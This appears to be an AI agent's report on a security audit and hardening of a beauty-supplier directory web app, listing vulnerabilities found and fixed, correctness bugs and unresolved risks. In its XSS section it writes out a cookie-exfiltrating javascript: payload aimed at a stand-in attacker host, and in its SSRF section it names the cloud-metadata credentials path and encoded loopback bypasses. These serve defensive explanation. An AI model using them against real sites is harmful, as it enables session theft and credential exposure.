# BeautySupply Hub — audit, fixes, and launch state

**What I did:** installed and ran the app, audited it across four dimensions, fixed everything critical and high plus the correctness bugs that would have caused real damage, added deployment configuration, and replaced the six fake demo listings with 17 researched real suppliers. All changes are committed to the branch `hardening-and-real-data` and written to your Desktop folder.

**Verification basis:** every finding below was confirmed by reading the code, and the serious ones by exploiting them against a running instance. Every fix was re-tested the same way. `npx tsc --noEmit` and `npm run build` are both clean.

---

## The four that mattered

### 1. Anyone could have logged in as admin — CRITICAL

`scripts/seed.ts` hardcoded the password `ChangeMe123!`, and `ADMIN_EMAIL` defaulted to `admin@example.com`. Both are in the public repo. So every deployment shipped with publicly known admin credentials, and the fix the seed itself recommended — "change it after first login" — **described a feature that did not exist**. I grepped the whole tree: there was no password-change route, no reset flow, no reset-token table. The only remediation available to you was a direct database write.

Compounding it, sign-in had no rate limit at all. Twelve wrong passwords completed in 139ms.

An attacker with that account gets: the full supplier CSV export including every business email and phone, every buyer request with contact details, the ability to approve claims and hand themselves ownership of any listing, and arbitrary job execution.

There was also a subtler path. The seed's `else` branch promoted whatever account already held `ADMIN_EMAIL` to admin — *without resetting its password*. Registration never verified email addresses. So an attacker could register `admin@example.com` as an ordinary buyer, wait for you to run `db:seed` (a routine, documented command), and be silently promoted to admin with a password only they knew.

**Fixed.** No hardcoded password: `ADMIN_PASSWORD`, or a random one printed once. bcrypt cost raised 10 → 12, minimum 12 characters with mixed case and a digit. Sign-in rate limited per IP (20/15min) and per IP+account (8/15min) — verified firing on attempt 9. The seed now refuses to promote a pre-existing account and tells you to do it deliberately. And I built the password-change flow at `/account/password` that the seed message had been promising.

### 2. Server-side request forgery reaching cloud metadata — HIGH

`src/lib/research.ts` fetched an admin-supplied URL with no validation of any kind. I proved all of this against a running instance:

```
direct loopback     LEAKED: "SECRET_IAM_CREDENTIALS_HERE"
via 302 redirect    LEAKED: "SECRET_IAM_CREDENTIALS_HERE"
```

The redirect case is the important one: a *public* attacker-owned domain returning `302 → http://127.0.0.1/...` was followed by undici and the internal body came back. Any host check at the entry point would have been bypassed by it. The response body is then written to `research_queue_items.rawExcerpt` and **rendered back on the admin page** — so pointing it at `169.254.169.254/latest/meta-data/iam/security-credentials/` displays your cloud IAM keys on screen. There was also no response size cap: an 80MB response buffered fully into memory in 668ms.

**Fixed.** http/https only, no credentials in the URL, port allow-list, DNS resolved and every returned address checked against loopback/private/link-local/CGNAT/reserved ranges, redirects followed manually so each hop is re-validated, 2MB streaming cap. Eight attack vectors now blocked, including octal (`0177.0.0.1`), decimal (`2130706433`) and IPv4-mapped IPv6 encodings — that last one initially slipped through because Node normalises `::ffff:127.0.0.1` to hex form `::ffff:7f00:1`, which my first regex missed. The legitimate fetch path still works.

### 3. Stored XSS via `javascript:` URLs — HIGH

No `.url()` validator existed anywhere in the codebase. React does **not** sanitise `javascript:` hrefs in production builds. A self-registered supplier could set `website` to `javascript:fetch('https://evil.tld/'+document.cookie)` and it rendered as a live link on the public profile. Anyone clicking "Visit website" ran attacker JavaScript on your origin — including the admin reviewing the listing, whose session then authorises every `/api/admin/*` route and the SSRF above.

Worse, `getSupplierBySlug` had no status filter, so a `pending_review` listing no admin had ever seen was **already publicly served**. The payload went live the moment it was submitted.

**Fixed** at both ends, which is necessary: URLs restricted to http(s) at input, and sanitised again at render via `safeExternalHref`. Note the edit route (`PATCH /api/suppliers/[id]`) had its own separate schema and was a second way in — I found that only after fixing the submit path. Non-public listings now 404.

### 4. Jobs that would have spammed real suppliers — HIGH

Four scheduled jobs re-selected the same rows every run because nothing was written back after a successful send. A supplier who left a draft listing for a month would receive **30+ identical reminders**. `failedEmailRetries` never marked the originating failure handled, so one transient SMTP error on Monday meant that supplier got a "just making sure our last message reached you" email every single day, forever.

Separately — and this one is nastier — `sendEmail` returned `ok: true` in console mode (the default, with no `EMAIL_API_KEY`). Callers persisted state on that: contacts marked "invited", follow-up sequences started, buyer requests advanced to `responses_received`, and the admin dashboard's "Outreach sent" metric all driven by console logs. **Deploy without a mail key and you'd see "500 invitations sent" while nothing left the building.**

`buyerRequestFollowups` also set status to `responses_received` merely because *we* sent a chase email. That status then removed the request from its own selection query — so the buyer was silently dropped, and both dashboards claimed suppliers had replied when none had.

**Fixed.** `sendEmail` now returns a distinct `delivered` flag; state is persisted on that, never on `ok`. Added an email dispatch log giving every job a cooldown check. Added `followed_up` as a distinct status. Verified: running all jobs twice back-to-back sends nothing the second time.

---

## Also fixed

**Security**

| Issue | Impact |
|---|---|
| Unsubscribe took a bare email, no token, no rate limit | Suppression blocks *transactional* mail too, and supplier emails are public on every profile — a scripted loop could permanently silence the entire directory. Now HMAC-signed; unsigned requests affect the newsletter only. |
| Rate limiter trusted leftmost `X-Forwarded-For` | Client-supplied. One header defeated every limit in the app. Now counts back from the right by `TRUSTED_PROXY_HOPS`. |
| No `.max()` on any string field | A 12MB "email" persisted successfully — unauthenticated disk fill. All fields capped. |
| Role frozen in the JWT, 30-day default session | A demoted admin kept access for a month. Now re-read from the DB every 5 min, 7-day cap. |
| Timing oracle on sign-in | Absent account 3.5ms vs wrong password 89ms — a clean user-enumeration signal. Now 337ms vs 342ms. |
| CSV formula injection in supplier export | `=HYPERLINK(...)` in a supplier name executes when you open the export. Leading `=+-@` now escaped. |
| Unescaped user text in admin notification emails | A stranger could put a working phishing link in a genuine, SPF/DKIM-passing email from your own domain. |
| Open redirect on `?callbackUrl=` | Post-login redirect to any external site. Same-origin only now. |
| `GET /api/admin/settings/matching-weights` unauthenticated | Leaked the exact ranking formula — a supplier could tune their listing to game match order. |

Plus security headers, and a startup guard that refuses to boot in production with a placeholder `SESSION_SECRET` or a localhost `PUBLIC_APP_URL`.

**Correctness**

- **Every profile edit destroyed 18 completeness points.** `categoryCount`/`shippingRegionCount` were passed on the submit and research-approve paths but omitted on PATCH. Fix a typo in your phone number and a 100%-complete profile silently became 84 — demoting the supplier in search order and match scoring, with nothing shown as missing.
- **Expired featured placements never expired.** `featuredUntil` is nullable and `NULL < now` is NULL in SQL, so listings featured via the admin PATCH route held top placement permanently. Featuring also overwrote `status` with `"featured"`, which is a member of `VERIFIED_SUPPLIER_STATUSES` — so an expired placement left the supplier passing your "verified only" filter forever, having paid nothing.
- **Matching weights were never validated to sum to 100.** The only check was cosmetic client-side text; the Save button wasn't even disabled. Setting all seven to 100 produced scores up to 700 stored in the same column as historical 0–100 values, making every stored score silently incomparable.
- **Generated category pages stated false counts.** The query had no category filter at all — a directory with 180 suppliers and 4 hair-oil listings would publish "We currently list 180 suppliers in Hair oils", with a "lowest MOQ in this category" figure taken from an unrelated listing. Both are factual claims on a public SEO page.
- Newsletter drafts named draft/suspended/archived businesses and embedded an internal ops metric in the publishable body.
- Job runner had no concurrency guard — three independent triggers exist, and a cron tick overlapping a manual retry sent every outreach email twice while advancing the step counter once. Also no retry cap: a deterministically failing job retried forever.
- `stale_profile_detection` used `lastCheckedAt < cutoff`, which is NULL for every self-submitted supplier — so the profiles most needing review were exactly the ones it could never see.
- `database_cleanup` deleted **unread** admin notifications despite the variable being named `oldReadNotifications`.
- "Lowest minimum order" sort led with suppliers who never disclosed an MOQ (SQLite sorts NULLs first on ASC), burying the genuinely low-MOQ ones — the flagship sort for your entire value proposition.
- Added the missing indexes on `ownerUserId`, `updatedAt`, `createdAt`, `lastCheckedAt`, `profileCompleteness`, `minOrderQuantity`, `buyerRequests.userId`, `campaignContacts.nextSendAt` and others used in WHERE/ORDER BY.

---

## Real supplier data

17 manufacturers replacing the six `example.com` demo listings, each verified by fetching the company's own site. Every row carries a `sourceUrl` pointing at the exact page and the supplier's **verbatim MOQ wording** in `adminNotes`.

Coverage: 5 US, 1 Canada, 4 UK, 3 EU (Latvia, Poland ×2), 2 South Korea, 2 UAE.

Published numeric MOQs: 4EverAlive 50 units · Envii Labs 60 · Cosmiko 250 · MB Professional / Private Label Labs / Cosmetic Lab / CosKorea 500 · Creative Cosmetics / Clover / KPrivateLabel 1,000 · Unicare 3,000. Selfnamed and Blanka state no minimum at all. RainShadow quotes 10 gallons of bulk, not units.

**Three are recorded with a null MOQ** — Issac Private Label, NISHA Manufacturing, L'Origine — because those sites advertise "low MOQs" without ever publishing a number. A null is the correct answer there; a plausible-looking guess would be a defect in a directory whose entire pitch is comparing minimum orders. One supplier (Made By Nature Labs) was skipped entirely: it claims "EU manufacturing" but names no country, and `countryId` is NOT NULL, so it couldn't be represented truthfully.

Everything imports as `public_source` — your own term for "found in public sources, not contacted or verified." Nothing is auto-marked verified. Demo rows are **archived, not deleted**, because `content_pages`, `messages` and `research_queue_items` reference suppliers with no `ON DELETE` rule — the `DELETE FROM suppliers WHERE is_demo = 1` your README recommended fails with a bare foreign-key error. README corrected.

---

## Deployment

`vercel.json` (daily cron), `.github/workflows/cron.yml` and a CI workflow running typecheck + build. README now has a real deploy checklist and security model.

**Two things you must set before going live:** `TRUSTED_PROXY_HOPS` (get it wrong and either every client shares one rate-limit bucket or the limits are bypassable) and `MAILING_ADDRESS` (CAN-SPAM requires a physical postal address in every commercial message — your outreach campaign is not lawful without it).

I also corrected the README's claim that moving to Postgres is "a one-line change". It isn't. `unixepoch()` doesn't exist there, `pg-core`'s `integer()` has no `mode` option so ~30 timestamp and 8 boolean columns need type changes plus data conversion, NULL sort ordering inverts, `count(*)` comes back as a *string* from node-postgres (so `total === 1` is false and your pluralisation breaks), and negative OFFSET raises an error instead of being tolerated. It's a schema rewrite plus a migration — do it before you have production data.

---

## What I did not fix

Deliberate calls, in rough priority order:

1. **Cold outreach still isn't GDPR-compliant.** I fixed the CAN-SPAM mechanics — signed unsubscribe in every message, honest "why you got this" wording (it previously claimed "because of your activity on BeautySupply Hub", which is false for an imported contact and is itself the kind of misleading statement the act prohibits), and a postal-address slot. But there's no Article 14 notice, no lawful-basis field on `campaign_contacts`, and **no data-erasure path anywhere in the product** despite your privacy policy promising one. If you email EU contacts, get advice before running a campaign.
2. **Payments grant entitlements before any charge settles.** `markPaymentStatus` has zero callers and there's no webhook route, so the moment you configure a real processor, listings become featured against permanently-pending charges. The admin UI also hardcodes `amountCents: 0`, and the dashboard's "Monthly revenue" sums test-mode charges with no date bound. Test mode masks all of this today.
3. **Claim approval doesn't verify the claimant controls the email.** `ownerUserId` is taken from the submitter's session while `contactEmail` is free text they also control — so an attacker can submit a claim quoting the real business email, and approval hands the listing to *their* account, not the address you vetted. It needs a confirmation token round-trip; that's a feature, not a patch.
4. **Rate limiting is still in-process.** Correct on one instance, defeated by horizontal scaling. Documented; swap for Redis before scaling out.
5. **Next.js 14.2.35 has a long list of advisories.** Upgrading is a breaking change and I didn't want to bundle it with security fixes you need to be able to review.
6. **Merge drops matches silently.** A single UPDATE across all rows hits the `(buyerRequestId, supplierId)` unique index if the two suppliers share a buyer request, and `.catch(() => {})` swallows the error — the merge reports success while every match stays pointing at the archived duplicate. It also never moves saved suppliers, claims, products or paid featured placements.
7. **`responseRate` and `leadsResponded` are never written.** So the 10%-weight response-rate factor in matching is a constant that can't discriminate, and the "sort by response rate" option orders by an all-NULL column.

---

## Running it

```bash
npm install
cp .env.example .env      # set SESSION_SECRET at minimum
npm run db:push
npm run db:seed           # prints a generated admin password ONCE
npm run db:seed:real -- --replace-demo
npm run dev
```

Branch `hardening-and-real-data` is committed locally in your Desktop folder — 44 files, +2,207/−236. I did not push it; review the diff first, then `git push -u origin hardening-and-real-data`. Your `.env` was left untouched. The transfer archive is in `_to_delete/` (the device bridge can't delete files, so you'll need to remove that folder yourself).
